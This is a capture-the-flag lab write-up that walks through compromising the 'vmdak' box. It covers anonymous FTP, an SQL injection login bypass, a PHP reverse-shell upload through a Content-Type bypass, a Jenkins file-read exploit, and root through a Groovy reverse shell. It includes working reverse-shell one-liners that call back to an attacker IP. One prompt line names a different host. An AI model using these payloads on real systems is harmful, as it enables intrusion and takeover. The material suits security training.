# vmdak

## Initial access

Ran an automated enumeration scan against the target host.

```
sudo autorecon 192.168.236.103
```

Open ports discovered:

- **21** — FTP (vsftpd 3.0.5)
  - Anonymous login allowed
- **22** — SSH (OpenSSH 9.6p1 Ubuntu 3ubuntu13.4 (Ubuntu Linux; protocol 2.0))
- **80** — HTTP (Apache httpd 2.4.58 ((Ubuntu)))
  - Additional webpages:
    - `http://192.168.236.103/icons/ubuntu-logo.png`
- **9443** — HTTPS (Apache httpd 2.4.58 ((Ubuntu)))

Explored FTP with anonymous login:

```
ftp anonymous@192.168.236.103
Connected to 192.168.236.103.
220 (vsFTPd 3.0.5)
331 Please specify the password.
Password:
230 Login successful.

ftp> ls -al
229 Entering Extended Passive Mode (|||30720|)
150 Here comes the directory listing.
drwxr-xr-x    2 65534    65534        4096 Sep 19  2024 .
drwxr-xr-x    2 65534    65534        4096 Sep 19  2024 ..
-rw-r--r--    1 0        0            1752 Sep 19  2024 config.xml

ftp> get config.xml
```

Downloaded `config.xml` and examined its contents:

```
cat config.xml
<?xml version='1.1' encoding='UTF-8'?>
<hudson>
  <disabledAdministrativeMonitors/>
  <version>2.401.2</version>
  <numExecutors>2</numExecutors>
  <mode>NORMAL</mode>
  <useSecurity>true</useSecurity>
  <authorizationStrategy class="hudson.security.FullControlOnceLoggedInAuthorizationStrategy">
    <denyAnonymousReadAccess>false</denyAnonymousReadAccess>
  </authorizationStrategy>
  <securityRealm class="hudson.security.HudsonPrivateSecurityRealm">
    <disableSignup>true</disableSignup>
    <enableCaptcha>false</enableCaptcha>
  </securityRealm>
  <disableRememberMe>false</disableRememberMe>
  <projectNamingStrategy class="jenkins.model.ProjectNamingStrategy$DefaultProjectNamingStrategy"/>
  <workspaceDir>${JENKINS_HOME}/workspace/${ITEM_FULL_NAME}</workspaceDir>
  <buildsDir>${ITEM_ROOTDIR}/builds</buildsDir>
  <jdks/>
  <viewsTabBar class="hudson.views.DefaultViewsTabBar"/>
  <myViewsTabBar class="hudson.views.DefaultMyViewsTabBar"/>
  <clouds/>
  <InitialRootPassword>/root/.jenkins/secrets/initialAdminPassword></InitialRootPassword>
  <scmCheckoutRetryCount>0</scmCheckoutRetryCount>
  <views>
    <hudson.model.AllView>
      <owner class="hudson" reference="../../.."/>
      <name>all</name>
      <filterExecutors>false</filterExecutors>
      <filterQueue>false</filterQueue>
      <properties class="hudson.model.View$PropertyList"/>
    </hudson.model.AllView>
  </views>
  <primaryView>all</primaryView>
  <slaveAgentPort>-1</slaveAgentPort>
  <label></label>
  <crumbIssuer class="hudson.security.csrf.DefaultCrumbIssuer">
    <excludeClientIPFromCrumb>false</excludeClientIPFromCrumb>
  </crumbIssuer>
  <nodeProperties/>
  <globalNodeProperties/>
  <nodeRenameMigrationNeeded>false</nodeRenameMigrationNeeded>
</hudson>
```

The configuration file revealed a Jenkins instance running version 2.401.2 (which retains `hudson.*` package names in its Java API). The path to the initial admin password was also noted: `/root/.jenkins/secrets/initialAdminPassword`.

Explored `http://192.168.236.103/`, which displayed the default Apache2 welcome page with no additional information.

Navigated to `https://192.168.236.103:9443`, which presented a **Fast5 Prison Management System**. Attempted login at `https://192.168.236.103:9443/Admin/login.php` using default credentials (`admin:admin123`), which succeeded.

Browsed the admin panel and found an entry in the leave records at `https://192.168.236.103:9443/Admin/leave_record.php`:

- Staff name: Malcom
- Reason: `Dont forget the password: RonnyCache001`

Searched for vulnerabilities in the Fast5 Prison Management System and found it is vulnerable to CVE-2024-48594 (unrestricted file upload leading to RCE).

Credit: [TL;DR — Prison Management System File Upload to RCE](https://x7331.gitbook.io/boxes/tl-dr/web/applications/prison-management-system#file-upload-to-rce)

Captured a POST request to `https://192.168.236.103:9443/Admin/add-admin.php` using Burp Suite:

```
------geckoformboundary4773dfb42f4b501c2443391232b12416
Content-Disposition: form-data; name="txtusername"

admin2
------geckoformboundary4773dfb42f4b501c2443391232b12416
Content-Disposition: form-data; name="txtfullname"

admin2
------geckoformboundary4773dfb42f4b501c2443391232b12416
Content-Disposition: form-data; name="txtpassword"

admin2
------geckoformboundary4773dfb42f4b501c2443391232b12416
Content-Disposition: form-data; name="txtphone"

1
------geckoformboundary4773dfb42f4b501c2443391232b12416
Content-Disposition: form-data; name="avatar"; filename="reverse_shell.php"
Content-Type: application/x-php
```

Modified the `Content-Type` header value to bypass the server-side filter and re-sent the POST request:

```
# new header value
Content-Type: image/png
```

Navigated to `https://192.168.236.103:9443/uploadImage/Profile/reverse_shell.php` and caught a reverse shell with `penelope`:

```
www-data@vmdak:/$ whoami
www-data
```

Searched for `local.txt`:

```
www-data@BitForge:/var/www/plan.bitforge.lab/public_html/www/upload/files/hrxk28$ find / -name local.txt 2>/dev/null
```

The file appeared to be in another user's directory and was inaccessible as `www-data`. Listed users on the target machine:

```
www-data@vmdak:/$ ls -al /home/
total 12
drwxr-xr-x  3 root  root  4096 Aug 20  2024 .
drwxr-xr-x 23 root  root  4096 Aug 20  2024 ..
drwxr-xr-x  2 vmdak vmdak 4096 Sep 19  2024 vmdak
```

Switched to the `vmdak` user using the password discovered in the leave records:

```
www-data@vmdak:/$ su vmdak
Password: RonnyCache001

$ whoami
vmdak
```

Retrieved the `local.txt` flag:

```
$ cd ~
$ cat local.txt
f9e4acc41512b4bccc897d97b70d47b7
```

### Alternative Initial Access — SQLi Authentication Bypass (CVE-2024-33288)

The Fast5 Prison Management System login at `/Admin/login.php` is vulnerable to CVE-2024-33288, an SQL injection authentication bypass. By supplying `admin' or '1'='1` as the username and any value (e.g., `123456`) as the password, authentication is bypassed without needing default credentials, landing directly on the admin dashboard. From there, the same file upload vulnerability (CVE-2024-48594) can be leveraged to obtain a reverse shell. Browsing the leave records still reveals the `RonnyCache001` password for lateral movement.

Credit: [The Husky Hacker — Vmdak Writeup](https://hackindex.io/index.php/writeups/vmdak)

## Privilege escalation

Stabilized the `vmdak` shell:

```
ssh vmdak@192.168.236.103
vmdak@192.168.236.103's password: RonnyCache001
$ python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("192.168.45.208",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")' &

# penelope
vmdak@vmdak:~$ whoami
vmdak
```

Uploaded `linpeas.sh` for enumeration:

```
scp linux/enum/linpeas.sh vmdak@192.168.236.103:/tmp
vmdak@192.168.236.103's password: RonnyCache001
```

Ran `linpeas.sh`:

```
vmdak@vmdak:~$ cd /tmp
vmdak@vmdak:/tmp$ ./linpeas.sh
```

LinPEAS identified a Jenkins process running as root on port 8080, bound to localhost:

```
root         898  0.0 10.1 3116484 204136 ?      Ssl  Nov28   0:29 /usr/bin/java -jar /root/jenkins.war --httpPort=8080 --httpListenAddress=127.0.0.1
```

Active ports confirmed Jenkins was listening on `127.0.0.1:8080`:

```
tcp        0      0 127.0.0.1:8080          0.0.0.0:*               LISTEN      -
```

LinPEAS also highlighted the Jenkins `config.xml` file at `/var/ftp/config.xml`, which contained the path to the initial admin password.

**NOTE**: `copyfail` worked

Pre-created the TUN interface and set up reusable routes for Ligolo:

```
sudo ip tuntap add user $USER mode tun ligolo
sudo ip link set ligolo up
sudo ip route add 240.0.0.1/32 dev ligolo
```

Set up local port forwarding using Ligolo, following the guide at [HackingArticles — Ligolo-ng](https://www.hackingarticles.in/a-detailed-guide-on-ligolo-ng/):

```
# Host
scp linux/pivot/ligolo-agent vmdak@192.168.236.103:/tmp
vmdak@192.168.236.103's password: RonnyCache001

./ligolo-proxy -selfcert

# Target
vmdak@vmdak:/tmp$ ./ligolo-agent -connect 192.168.45.208:11601 -ignore-cert &

# Host
ligolo-ng » session
? Specify a session : 1 - vmdak@vmdak.local - 192.168.236.103:36030 - 005056abd435
[Agent : vmdak@vmdak.local] » tunnel_start
INFO[0023] Starting tunnel to vmdak@vmdak.local (005056abd435)
```

Browsed `http://240.0.0.1:8080`, which displayed a Jenkins instance running version 2.401.2.

Searched for vulnerabilities against Jenkins 2.401.2:

```
searchsploit jenkins
----------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                     |  Path
----------------------------------------------------------------------------------- ---------------------------------
CloudBees Jenkins 2.32.1 - Java Deserialization                                      | java/dos/41965.txt
Jenkins - Script-Console Java Execution (Metasploit)                               | multiple/remote/24272.rb
Jenkins - XStream Groovy classpath Deserialization (Metasploit)                    | multiple/remote/43375.rb
Jenkins 1.523 - Persistent HTML Code                                               | php/webapps/30408.txt
Jenkins 1.578 - Multiple Vulnerabilities                                           | multiple/webapps/34587.txt
Jenkins 1.626 - Cross-Site Request Forgery / Code Execution                        | java/webapps/37999.txt
Jenkins 1.633 - Credential Recovery                                                | java/webapps/38664.py
Jenkins 2.137 and Pipeline Groovy Plugin 2.61 - ACL Bypass and Metaprogramming Rem | java/remote/46572.rb
Jenkins 2.150.2 - Remote Command Execution (Metasploit)                            | linux/webapps/46352.rb
Jenkins 2.235.3 - 'Description' Stored XSS                                         | java/webapps/49237.txt
Jenkins 2.235.3 - 'tooltip' Stored Cross-Site Scripting                            | java/webapps/49232.txt
Jenkins 2.235.3 - 'X-Forwarded-For' Stored XSS                                     | java/webapps/49244.txt
Jenkins 2.441 - Local File Inclusion                                               | java/webapps/51993.py
Jenkins 2.63 - Sandbox bypass in pipeline: Groovy plug-in                          | java/webapps/48904.txt
Jenkins build-metrics plugin 1.3 - 'label' Cross-Site Scripting                    | java/webapps/47598.py
Jenkins CI Script Console - Command Execution (Metasploit)                         | multiple/remote/24206.rb
Jenkins CLI - HTTP Java Deserialization (Metasploit)                               | linux/remote/44642.rb
Jenkins CLI - RMI Java Deserialization (Metasploit)                                | java/remote/38983.rb
Jenkins Dependency Graph View Plugin 0.13 - Persistent Cross-Site Scripting        | java/webapps/47111.txt
Jenkins Gitlab Hook Plugin 1.4.2 - Reflected Cross-Site Scripting                  | java/webapps/47927.txt
Jenkins Mailer Plugin < 1.20 - Cross-Site Request Forgery (Send Email)             | linux/webapps/44843.py
Jenkins Plugin Script Security 1.49/Declarative 1.3.4/Groovy 2.60 - Remote Code Ex | java/webapps/46453.py
Jenkins Plugin Script Security < 1.50/Declarative < 1.3.4.1/Groovy < 2.61.1 - Remo | java/webapps/46427.txt
Jenkins Software RakNet 3.72 - Remote Integer Underflow                            | multiple/remote/33802.txt
SonarQube Jenkins Plugin - Plain Text Password                                     | php/webapps/30409.txt
----------------------------------------------------------------------------------- ---------------------------------
```

The Jenkins instance is vulnerable to local file inclusion. Downloaded and ran the exploit (Exploit-DB 51993):

```
searchsploit -m 51993

python3 51993.py -u http://240.0.0.1:8080 -p /root/.jenkins/secrets/initialAdminPassword
140ef31373034d19a77baa9c6b84a200
```

Entered the `initialAdminPassword` at `http://240.0.0.1:8080`, which triggered the Jenkins setup wizard.

Generated a Groovy reverse shell payload from [RevShells](https://www.revshells.com/):

```
String host="192.168.45.208";int port=4444;String cmd="bash";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

Executed the Groovy reverse shell from the Jenkins Script Console at `http://240.0.0.1:8080/manage/script` and caught the shell with `penelope`:

```
root@vmdak:/# whoami
root
```

> Press F12 in `penelope` to return to the main menu without closing the shell.

Retrieved the `proof.txt` flag:

```
root@vmdak:/# cd /root
root@vmdak:~# cat proof.txt
e96097672dc802d5cf71495c535f9e6f
```

### Alternative Privilege Escalation — sudo CVE-2025-32463

LinPEAS identified `sudo` version 1.9.15p5 on the target, which is vulnerable to CVE-2025-32463. This vulnerability allows a user with sudo privileges to escalate to root by exploiting a race condition in how sudo handles certain command arguments. By downloading and running a proof-of-concept exploit from [GitHub](https://github.com/zinzloun/CVE-2025-32463), root-level privilege escalation can be achieved without needing to interact with the Jenkins instance at all.

An alternate path mentioned in the same write-up involves finding MySQL credentials in the web root (`root:sqlCr3ds3xp0seD`), connecting to MySQL, and querying the `tblleave` table to extract user hashes and the plaintext password `RonnyCache001`, which is reused for the `vmdak` system account.

Credit: [dsec.blog — vmdak (PG) Writeup](https://dsec.blog/vmdak-pg)
